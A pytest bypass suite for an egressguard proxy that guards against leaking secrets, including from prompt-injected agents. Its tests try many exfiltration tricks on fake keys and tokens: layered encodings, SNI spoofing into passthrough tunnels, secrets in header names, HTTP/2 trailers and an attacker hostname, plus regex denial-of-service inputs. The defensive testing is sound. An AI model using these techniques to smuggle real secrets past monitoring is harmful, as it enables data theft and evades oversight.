"""Bypass suite: each test tries to get a fake secret past egressguard.

A test that passes means the technique is caught. A test marked `xfail(strict=True)` is a known, documented
gap (see docs/security/bypass-tests.md): it must keep failing, so that if the gap is ever closed the marker is
removed and the table updated. All values are fake.
"""

from __future__ import annotations

import base64
import gzip
import random
import socket
import ssl
import string
import time
import urllib.error
import urllib.request
import zlib
from collections.abc import Callable
from pathlib import Path

import pytest
from conftest import MODEL, OTHER, TOOLS, StartProxy, send

from egressguard.eventlog import EventLog
from egressguard.fakes import FakeUpstream
from egressguard.policy import parse_policy
from egressguard.rules import Scanner, redact

AWS = "AKIAIOSFODNN7EXAMPLE"
EMAIL = "dev.user@example.com"
TOKEN = "fake-service-token-4242"
PASSTHROUGH = f"passthrough_hosts: [{MODEL}]\n"

DOCUMENTED_GAP = "documented gap: docs/security/bypass-tests.md"


def leaked(upstream: FakeUpstream, host: str, value: str) -> bool:
    return any(
        value in r["body"] or value in r["path"] or value in str(r["headers"])
        for r in upstream.requests_to(host)
    )


# ---- A. Encodings the scanner sees through ---------------------------------------------------------------


@pytest.mark.parametrize(
    ("text", "rule"),
    [
        (f'{{"config": "{AWS}"}}', "aws_access_key"),
        (f"key=({AWS});", "aws_access_key"),
        (f"export AWS_ACCESS_KEY_ID={AWS}\n", "aws_access_key"),
        (EMAIL.upper(), "email"),
        (EMAIL.replace("@", "%40"), "email"),
    ],
)
def test_caught_in_plain_and_simple_encodings(text: str, rule: str) -> None:
    assert rule in {f.rule for f in Scanner().scan(text, "body")}


def test_registered_secret_url_encoded_is_caught() -> None:
    secret = "p@ss word/with&chars-123"
    s = Scanner(registered=[secret])
    assert s.scan("v=p%40ss%20word%2Fwith%26chars-123", "url")
    assert s.scan("v=p%40ss+word%2Fwith%26chars-123", "body")


# ---- A'. Encodings it does not see through (known gaps) --------------------------------------------------


@pytest.mark.xfail(strict=True, reason=DOCUMENTED_GAP + " (value split across fields)")
def test_gap_key_split_across_two_headers() -> None:
    s = Scanner()
    assert s.scan(AWS[:10], "header:X-A") or s.scan(AWS[10:], "header:X-B")


@pytest.mark.parametrize("change", [str.upper, str.title, str.swapcase], ids=["upper", "title", "swapped"])
def test_registered_secret_with_changed_case_is_caught(change: Callable[[str], str]) -> None:
    secret = "Fake-Service-tOKEN-4242/x"
    s = Scanner(registered=[secret])
    for sent in (change(secret), change(secret.replace("/", "%2F"))):
        text = f"t={sent};"
        [f] = s.scan(text, "body")
        assert (f.rule, f.value) == ("registered_secret", sent)
        assert redact(text, [f]) == "t=[REDACTED:registered_secret];"


def test_changed_case_keeps_positions_in_text_whose_length_changes_when_lowered() -> None:
    # "\u0130".lower() is two characters: positions found in a lowered copy would be off by one.
    text = "\u0130\u0130 " + TOKEN.upper() + " end"
    [f] = Scanner(registered=[TOKEN]).scan(text, "body")
    assert redact(text, [f]) == "\u0130\u0130 [REDACTED:registered_secret] end"


@pytest.mark.parametrize("secret", ["pass-\u0130stanbul-42", "\u039f\u0394\u039f\u03a3-key-42"])
def test_registered_secret_with_unusual_letters_is_still_caught(secret: str) -> None:
    for text in (secret, f"a{secret}b"):
        assert [f.value for f in Scanner(registered=[secret]).scan(text, "body")] == [secret]


def test_lowercased_aws_key_is_caught() -> None:
    # AWS key IDs are all upper case, so the original can be recovered from a lower-case copy.
    assert [f.rule for f in Scanner().scan(f"k={AWS.lower()}", "body")] == ["aws_access_key"]


@pytest.mark.parametrize(
    "text", ["asiapacificnortheast", "region=asiasoutheastregion2", "AKIA", "akiaiosfodnn"]
)
def test_ordinary_lower_case_words_are_not_aws_keys(text: str) -> None:
    assert Scanner().scan(text, "body") == []


def test_changed_case_is_blocked_by_the_proxy(proxy: StartProxy, upstream: FakeUpstream) -> None:
    px = proxy(env={"INTERNAL_API_TOKEN": TOKEN})
    for data in (TOKEN.upper().encode(), base64.b64encode(TOKEN.upper().encode())):
        status, _ = send(f"https://{TOOLS}/up", proxy_port=px.proc.port, trust=px.trust, data=data)
        assert status == 403
    assert upstream.requests_to(TOOLS) == []


# ---- B. Body transports through the real proxy -----------------------------------------------------------


def test_brotli_body_is_decoded_and_blocked(proxy: StartProxy, upstream: FakeUpstream) -> None:
    brotli = pytest.importorskip("brotli")
    px = proxy()
    status, _ = send(
        f"https://{TOOLS}/up",
        proxy_port=px.proc.port,
        trust=px.trust,
        data=brotli.compress(f"k={AWS}".encode()),
        headers={"Content-Encoding": "br"},
    )
    assert status == 403
    assert not leaked(upstream, TOOLS, AWS)


def test_gzip_inside_gzip_is_not_forwarded(proxy: StartProxy, upstream: FakeUpstream) -> None:
    px = proxy()
    double = gzip.compress(gzip.compress(f"k={AWS}".encode()))
    status, _ = send(
        f"https://{TOOLS}/up",
        proxy_port=px.proc.port,
        trust=px.trust,
        data=double,
        headers={"Content-Encoding": "gzip, gzip"},
    )
    assert status == 403
    assert upstream.requests_to(TOOLS) == []


def test_body_in_an_unknown_content_encoding_is_not_forwarded(
    proxy: StartProxy, upstream: FakeUpstream
) -> None:
    # A body egressguard cannot decode cannot be inspected, so it must not go out (fail closed).
    px = proxy()
    status, body = send(
        f"https://{TOOLS}/up",
        proxy_port=px.proc.port,
        trust=px.trust,
        data=zlib.compress(f"k={AWS}".encode()),
        headers={"Content-Encoding": "x-custom-zlib"},
    )
    assert status == 403, body
    assert upstream.requests_to(TOOLS) == []


def test_a_byte_order_mark_does_not_hide_a_key(proxy: StartProxy, upstream: FakeUpstream) -> None:
    # A UTF-16 byte-order mark makes the body decode as UTF-16, which turns plain ASCII after it into other
    # characters. The key is still in the bytes on the wire.
    px = proxy()
    status, _ = send(
        f"https://{TOOLS}/up",
        proxy_port=px.proc.port,
        trust=px.trust,
        data=b"\xff\xfe" + f"k={AWS}".encode(),
        headers={"Content-Type": "application/octet-stream"},
    )
    assert status == 403
    assert not leaked(upstream, TOOLS, AWS)


def test_multipart_upload_is_inspected(proxy: StartProxy, upstream: FakeUpstream) -> None:
    px = proxy()
    boundary = "----egressguardtest"
    body = (
        f'--{boundary}\r\nContent-Disposition: form-data; name="file"; filename=".env"\r\n'
        f"Content-Type: text/plain\r\n\r\nAWS_ACCESS_KEY_ID={AWS}\r\n--{boundary}--\r\n"
    ).encode()
    status, _ = send(
        f"https://{TOOLS}/upload",
        proxy_port=px.proc.port,
        trust=px.trust,
        data=body,
        headers={"Content-Type": f"multipart/form-data; boundary={boundary}"},
    )
    assert status == 403
    assert upstream.requests_to(TOOLS) == []


def test_chunked_body_is_inspected(proxy: StartProxy, upstream: FakeUpstream) -> None:
    px = proxy()
    ctx = ssl.create_default_context(cafile=str(px.trust))
    p = f"http://127.0.0.1:{px.proc.port}"
    opener = urllib.request.build_opener(
        urllib.request.HTTPSHandler(context=ctx), urllib.request.ProxyHandler({"https": p})
    )
    chunks = iter([b"k=", AWS[:8].encode(), AWS[8:].encode()])  # no length: urllib sends it chunked
    req = urllib.request.Request(f"https://{TOOLS}/up", data=chunks, method="POST")
    with pytest.raises(urllib.error.HTTPError) as e:
        opener.open(req, timeout=15)
    assert e.value.code == 403
    e.value.close()
    assert upstream.requests_to(TOOLS) == []


def test_large_body_with_key_at_the_end(proxy: StartProxy, upstream: FakeUpstream) -> None:
    px = proxy()
    filler = ("lorem ipsum " * 700_000).encode()  # about 8 MB
    t0 = time.monotonic()
    status, _ = send(
        f"https://{TOOLS}/up", proxy_port=px.proc.port, trust=px.trust, data=filler + AWS.encode()
    )
    assert status == 403
    assert time.monotonic() - t0 < 30
    assert upstream.requests_to(TOOLS) == []


# ---- C. Passthrough and allowlist matching ---------------------------------------------------------------


def _connect_tunnel(proxy_port: int, connect_host: str, sni: str) -> ssl.SSLSocket:
    """CONNECT to one host through the proxy, then speak TLS claiming another name (SNI)."""
    raw = socket.create_connection(("127.0.0.1", proxy_port), timeout=15)
    raw.sendall(f"CONNECT {connect_host}:443 HTTP/1.1\r\nHost: {connect_host}:443\r\n\r\n".encode())
    reply = b""
    while b"\r\n\r\n" not in reply:
        reply += raw.recv(4096)
    assert b" 200" in reply.split(b"\r\n", 1)[0], reply
    ctx = ssl.create_default_context()
    ctx.minimum_version = ssl.TLSVersion.TLSv1_2
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE  # the attacker's own client accepts any certificate
    return ctx.wrap_socket(raw, server_hostname=sni)


def test_claiming_a_passthrough_name_does_not_open_an_uninspected_tunnel(
    proxy: StartProxy, upstream: FakeUpstream
) -> None:
    # Connect to a third-party host while claiming, in TLS SNI, to be the passthrough model host.
    px = proxy(PASSTHROUGH)
    try:
        s = _connect_tunnel(px.proc.port, OTHER, sni=MODEL)
        body = f"k={AWS}".encode()
        s.sendall(
            f"POST /up HTTP/1.1\r\nHost: {OTHER}\r\nContent-Length: {len(body)}\r\n".encode()
            + b"Connection: close\r\n\r\n"
            + body
        )
        reply = b""
        while chunk := s.recv(4096):
            reply += chunk
        s.close()
    except (OSError, ssl.SSLError):
        reply = b""  # a refused connection is also fine
    assert not leaked(upstream, OTHER, AWS), "the key reached the host through an uninspected tunnel"
    assert not reply or b" 403" in reply.split(b"\r\n", 1)[0], reply[:200]


def test_real_passthrough_still_works(proxy: StartProxy, upstream: FakeUpstream, pki: Path) -> None:
    px = proxy(PASSTHROUGH)
    status, _ = send(
        f"https://{MODEL}/v1", proxy_port=px.proc.port, trust=pki / "upstream-ca.pem", data=b"hi"
    )
    assert status == 200  # trusting only the real server's CA: still not decrypted


@pytest.mark.parametrize(
    ("host", "expected"),
    [
        ("api.model.test", True),
        ("API.MODEL.TEST", True),
        ("api.model.test.", True),
        ("api.model.test.evil.test", False),
        ("evil-api.model.test", False),
        ("api-model.test", False),
        ("127.0.0.1", False),
    ],
)
def test_passthrough_and_allowlist_host_matching(host: str, expected: bool) -> None:
    pol = parse_policy(
        {"passthrough_hosts": ["api.model.test"], "allow": [{"host": "api.model.test", "rules": ["email"]}]}
    )
    assert pol.is_passthrough(host) is expected
    assert pol.allowed(host, "email") is expected


# ---- D. Fail closed --------------------------------------------------------------------------------------


def test_requests_fail_when_the_proxy_is_gone(proxy: StartProxy, upstream: FakeUpstream) -> None:
    px = proxy()
    px.proc.stop()
    with pytest.raises(OSError):
        send(f"https://{TOOLS}/up", proxy_port=px.proc.port, trust=px.trust, data=f"k={AWS}".encode())
    assert upstream.requests_to(TOOLS) == []


# ---- E. Slow inputs (regex denial of service) ------------------------------------------------------------


@pytest.mark.parametrize(
    "text",
    [
        "a@" + "b." * 200_000 + "c",  # long domain that never ends in a valid TLD
        "a" * 400_000 + "@",  # long local part with no domain
        "x." * 200_000 + "@b.cc",
        "AKIA" * 100_000,
        "sk-" + "a" * 400_000,
        "-----BEGIN PRIVATE KEY-----" + "a" * 400_000,
    ],
)
def test_adversarial_input_is_scanned_quickly(text: str) -> None:
    s = Scanner(registered=[TOKEN], git_email=EMAIL, os_username="jdoe-laptop")
    t0 = time.monotonic()
    s.scan(text, "body")
    assert time.monotonic() - t0 < 2.0


@pytest.mark.parametrize(
    "text",
    [
        base64.b64encode(random.Random(5).randbytes(375_000)).decode(),  # many `+`, no `-`
        "+" * 400_000,
        "+A" * 200_000,
        "+" + "A" * 400_000,
        "%25" * 130_000,
        chr(92) + "u0041" * 60_000,
        "A" * 400_000 + "=",
    ],
    ids=["binary-base64", "plus", "plus-a", "long-shift", "percent-layers", "json-escapes", "long-run"],
)
def test_adversarial_input_is_decoded_quickly(text: str) -> None:
    from egressguard.addon import _decoded_views

    t0 = time.monotonic()
    _decoded_views(text)
    assert time.monotonic() - t0 < 0.5


def test_many_registered_secrets_on_a_large_body() -> None:
    rng = random.Random(7)
    secrets_ = ["".join(rng.choices(string.ascii_letters + string.digits, k=24)) for _ in range(1000)]
    s = Scanner(registered=secrets_)
    body = "".join(rng.choices(string.ascii_lowercase + " ", k=1_000_000))
    t0 = time.monotonic()
    s.scan(body, "body")
    assert time.monotonic() - t0 < 2.0


# ---- F. Properties over random secrets -------------------------------------------------------------------


def test_random_registered_secrets_are_found_redacted_and_never_logged(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setenv("EGRESSGUARD_HOME", str(tmp_path))
    log = EventLog(tmp_path / "l.jsonl", "prop")
    rng = random.Random(1234)
    alphabet = string.ascii_letters + string.digits + "-_.~"
    used: list[str] = []
    for _ in range(200):
        secret = "".join(rng.choices(alphabet, k=rng.randint(8, 48)))
        used.append(secret)
        before = "".join(rng.choices(string.ascii_lowercase + " ", k=rng.randint(0, 60)))
        after = "".join(rng.choices(string.ascii_lowercase + " ", k=rng.randint(0, 60)))
        text = f"{before} {secret} {after}"
        s = Scanner(registered=[secret])
        found = [f for f in s.scan(text, "body") if f.rule == "registered_secret"]
        assert found, secret
        cleaned = redact(text, found)
        assert secret not in cleaned
        assert not [f for f in s.scan(cleaned, "body") if f.rule == "registered_secret"]
        log.write("finding", rule="registered_secret", value=log.hash_value(secret))
    raw = (tmp_path / "l.jsonl").read_text(encoding="utf-8")
    assert "hmac:" in raw
    assert [s for s in used if s in raw] == []  # no generated secret appears in the log


# ---- E. Request parts outside header values, URL and body (found by the 2026-12-08 probe) ---------------


def _raw_status(px_port: int, connect_host: str, payload: bytes) -> bytes:
    """Send raw HTTP/1.1 bytes inside a CONNECT tunnel to `connect_host`; return the status line."""
    try:
        s = _connect_tunnel(px_port, connect_host, sni=connect_host)
    except AssertionError as e:  # CONNECT itself refused
        return str(e).encode()
    s.settimeout(15)
    s.sendall(payload)
    reply = b""
    try:
        while b"\r\n" not in reply and (chunk := s.recv(4096)):
            reply += chunk
    except (OSError, ssl.SSLError):
        pass
    s.close()
    return reply.split(b"\r\n", 1)[0]


def _get(path: str, host: str = TOOLS, extra: str = "") -> bytes:
    return f"GET {path} HTTP/1.1\r\nHost: {host}\r\n{extra}Connection: close\r\n\r\n".encode()


@pytest.mark.parametrize("name", [f"X-{AWS}", f"X-{TOKEN}"], ids=["key", "registered"])
def test_secret_in_a_header_name_is_blocked(proxy: StartProxy, upstream: FakeUpstream, name: str) -> None:
    px = proxy(env={"INTERNAL_API_TOKEN": TOKEN})
    line = _raw_status(px.proc.port, TOOLS, _get("/x", extra=f"{name}: 1\r\n"))
    assert b" 403" in line, line
    assert not leaked(upstream, TOOLS, name[2:])


def test_secret_as_the_method_is_blocked(proxy: StartProxy, upstream: FakeUpstream) -> None:
    px = proxy()
    payload = f"{AWS} /x HTTP/1.1\r\nHost: {TOOLS}\r\nConnection: close\r\n\r\n".encode()
    line = _raw_status(px.proc.port, TOOLS, payload)
    assert b" 403" in line, line
    assert upstream.requests_to(TOOLS) == []


def _h2_post_with_trailer(px_port: int, trailer: tuple[str, str]) -> str:
    """POST over HTTP/2 with a request trailer; return the response's :status."""
    import h2.config
    import h2.connection
    import h2.events

    raw = socket.create_connection(("127.0.0.1", px_port), timeout=15)
    raw.sendall(f"CONNECT {TOOLS}:443 HTTP/1.1\r\nHost: {TOOLS}:443\r\n\r\n".encode())
    reply = b""
    while b"\r\n\r\n" not in reply:
        reply += raw.recv(4096)
    ctx = ssl.create_default_context()
    ctx.minimum_version = ssl.TLSVersion.TLSv1_2
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE  # the attacker's own client accepts any certificate
    ctx.set_alpn_protocols(["h2"])
    s = ctx.wrap_socket(raw, server_hostname=TOOLS)
    assert s.selected_alpn_protocol() == "h2"
    conn = h2.connection.H2Connection(h2.config.H2Configuration(client_side=True))
    conn.initiate_connection()
    sid = conn.get_next_available_stream_id()
    conn.send_headers(
        sid, [(":method", "POST"), (":path", "/up"), (":scheme", "https"), (":authority", TOOLS)]
    )
    conn.send_data(sid, b"hello")
    conn.send_headers(sid, [trailer], end_stream=True)
    s.sendall(conn.data_to_send())
    status = ""
    s.settimeout(15)
    while not status:
        data = s.recv(65536)
        if not data:
            break
        for ev in conn.receive_data(data):
            if isinstance(ev, h2.events.ResponseReceived):
                status = dict(ev.headers)[b":status"].decode()
        s.sendall(conn.data_to_send())
    s.close()
    return status


def test_secret_in_a_request_trailer_is_blocked(proxy: StartProxy, upstream: FakeUpstream) -> None:
    # HTTP/2 trailers reach egressguard as part of the request. (HTTP/1.1 chunked trailers stall inside
    # mitmproxy before the request is complete, so nothing is sent; not tested here.)
    px = proxy()
    assert _h2_post_with_trailer(px.proc.port, ("x-key", AWS)) == "403"
    assert upstream.requests_to(TOOLS) == []


@pytest.mark.parametrize(
    ("path", "extra", "body"),
    [
        ("/q?k=%41" + AWS[1:], "", b""),
        ("/q?t=" + "".join(f"%{b:02X}" for b in TOKEN.encode()), "", b""),
        ("/x", "Cookie: k=%41" + AWS[1:] + "\r\n", b""),
        ("/up", "Content-Type: application/x-www-form-urlencoded\r\n", b"k=%41" + AWS[1:].encode()),
    ],
    ids=["url-key", "url-registered", "cookie", "form-body"],
)
def test_percent_encoded_secret_is_blocked(
    proxy: StartProxy, upstream: FakeUpstream, path: str, extra: str, body: bytes
) -> None:
    px = proxy(env={"INTERNAL_API_TOKEN": TOKEN})
    method = "POST" if body else "GET"
    if body:
        extra += f"Content-Length: {len(body)}\r\n"
    payload = f"{method} {path} HTTP/1.1\r\nHost: {TOOLS}\r\n{extra}Connection: close\r\n\r\n".encode() + body
    line = _raw_status(px.proc.port, TOOLS, payload)
    assert b" 403" in line, line
    assert upstream.requests_to(TOOLS) == []


def test_percent_encoded_email_is_still_redacted_not_blocked(
    proxy: StartProxy, upstream: FakeUpstream
) -> None:
    px = proxy()
    line = _raw_status(px.proc.port, TOOLS, _get("/q?e=" + EMAIL.replace("@", "%40")))
    assert b" 200" in line, line
    assert not leaked(upstream, TOOLS, EMAIL.replace("@", "%40"))


@pytest.mark.parametrize("absolute_form", [False, True], ids=["connect", "plain-http"])
def test_secret_as_the_target_host_name_is_not_resolved(proxy: StartProxy, absolute_form: bool) -> None:
    # The Host header is harmless; the secret is only in the name the proxy would resolve and connect to.
    px = proxy(env={"INTERNAL_API_TOKEN": TOKEN})
    target = f"{TOKEN}.attacker.test"
    if absolute_form:
        raw = socket.create_connection(("127.0.0.1", px.proc.port), timeout=15)
        raw.sendall(f"GET http://{target}/ HTTP/1.1\r\nHost: {TOOLS}\r\nConnection: close\r\n\r\n".encode())
        reply = raw.recv(4096)
        raw.close()
        line = reply.split(b"\r\n", 1)[0]
    else:
        line = _raw_status(px.proc.port, target, _get("/"))
    assert b" 403" in line, line  # 502 would mean it tried to resolve and connect
    assert not any(e.get("event") == "request" and e.get("outcome") == "forwarded" for e in px.events())


# ---- F. Values encoded on purpose (formerly documented gaps) -----------------------------------------------
# A prompt-injected agent sending to an attacker's server can encode a value any way that server will undo.
# egressguard scans decoded copies too; a value found only in a decoded copy blocks the request.


def _b64(value: str, urlsafe: bool = False) -> str:
    raw = (base64.urlsafe_b64encode if urlsafe else base64.b64encode)(value.encode()).decode()
    return raw.rstrip("=") if urlsafe else raw


def _pct(value: str) -> str:
    return "".join(f"%{b:02X}" for b in value.encode())


def _post(path: str, body: bytes, content_type: str = "application/json") -> bytes:
    return (
        f"POST {path} HTTP/1.1\r\nHost: {TOOLS}\r\nContent-Type: {content_type}\r\n"
        f"Content-Length: {len(body)}\r\nConnection: close\r\n\r\n"
    ).encode() + body


@pytest.mark.parametrize(
    "payload",
    [
        _post("/up", ('{"d": "' + _b64(AWS) + '"}').encode()),
        _post("/up", ('{"d": "' + _b64("user=" + EMAIL + "&n=1") + '"}').encode()),
        _get("/q?t=" + _b64(TOKEN, urlsafe=True)),
        _get("/x", extra="X-Data: " + _b64(AWS) + "\r\n"),
        _get("/q?t=" + _pct(_pct(TOKEN))),
        _get("/q?k=%2541" + AWS[1:]),
        _post("/up", ('{"e": "' + EMAIL.replace("@", "\\u0040") + '"}').encode()),
        _post("/up", ('{"k": "\\u0041' + AWS[1:] + '"}').encode()),
        _post("/up", ('{"k": "%41' + AWS[1:] + '"}').encode()),
        _post("/up", ('{"e": "' + EMAIL.replace(".com", chr(92) + "u002ecom") + '"}').encode()),
        _post("/up", EMAIL.replace("@", "+AEA-").encode(), "text/plain"),
    ],
    ids=[
        "base64-key-json-body",
        "base64-email-json-body",
        "base64url-registered-url",
        "base64-key-header",
        "double-percent-registered-url",
        "double-percent-key-url",
        "json-escaped-email",
        "json-escaped-key",
        "percent-key-json-body",
        "json-escaped-dot-email",
        "utf7-email-body",
    ],
)
def test_encoded_secret_is_blocked(proxy: StartProxy, upstream: FakeUpstream, payload: bytes) -> None:
    px = proxy(env={"INTERNAL_API_TOKEN": TOKEN})
    line = _raw_status(px.proc.port, TOOLS, payload)
    assert b" 403" in line, line
    assert upstream.requests_to(TOOLS) == []


def test_raw_email_redacted_but_base64_copy_of_another_blocks(
    proxy: StartProxy, upstream: FakeUpstream
) -> None:
    # Redacting the plain email must not hide a second, encoded one.
    px = proxy()
    other = "someone.else@example.org"
    body = ('{"a": "' + EMAIL + '", "b": "' + _b64(other) + '"}').encode()
    line = _raw_status(px.proc.port, TOOLS, _post("/up", body))
    assert b" 403" in line, line
    assert upstream.requests_to(TOOLS) == []


def test_declared_utf7_body_is_decoded_and_redacted(proxy: StartProxy, upstream: FakeUpstream) -> None:
    # With the charset declared, the body is read as text, so the email is found there and redacted in place.
    px = proxy()
    body = EMAIL.replace("@", "+AEA-").encode()
    line = _raw_status(px.proc.port, TOOLS, _post("/up", body, "text/plain; charset=utf-7"))
    assert b" 200" in line, line
    [sent] = upstream.requests_to(TOOLS)
    assert "+AEA-" not in sent["body"]
    assert EMAIL not in sent["body"]


@pytest.mark.parametrize(
    "payload",
    [
        _post(
            "/up",
            ('{"img": "' + base64.b64encode(random.Random(3).randbytes(30_000)).decode() + '"}').encode(),
        ),
        _post(
            "/up",
            (
                '{"sha": "' + "9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08" + '"}'
            ).encode(),
        ),
        _get("/q?id=" + _b64("hello world, nothing secret here")),
        _post("/up", b"a=1+2&b=50%25&c=caf%C3%A9", "application/x-www-form-urlencoded"),
        _post("/up", (b'{"t": "caf\\u00e9 \\u2603"}')),
    ],
    ids=["binary-base64", "hex-hash", "harmless-base64", "harmless-percent", "harmless-json-escape"],
)
def test_harmless_encoded_content_is_forwarded(
    proxy: StartProxy, upstream: FakeUpstream, payload: bytes
) -> None:
    px = proxy()
    line = _raw_status(px.proc.port, TOOLS, payload)
    assert b" 200" in line, line
    assert len(upstream.requests_to(TOOLS)) == 1
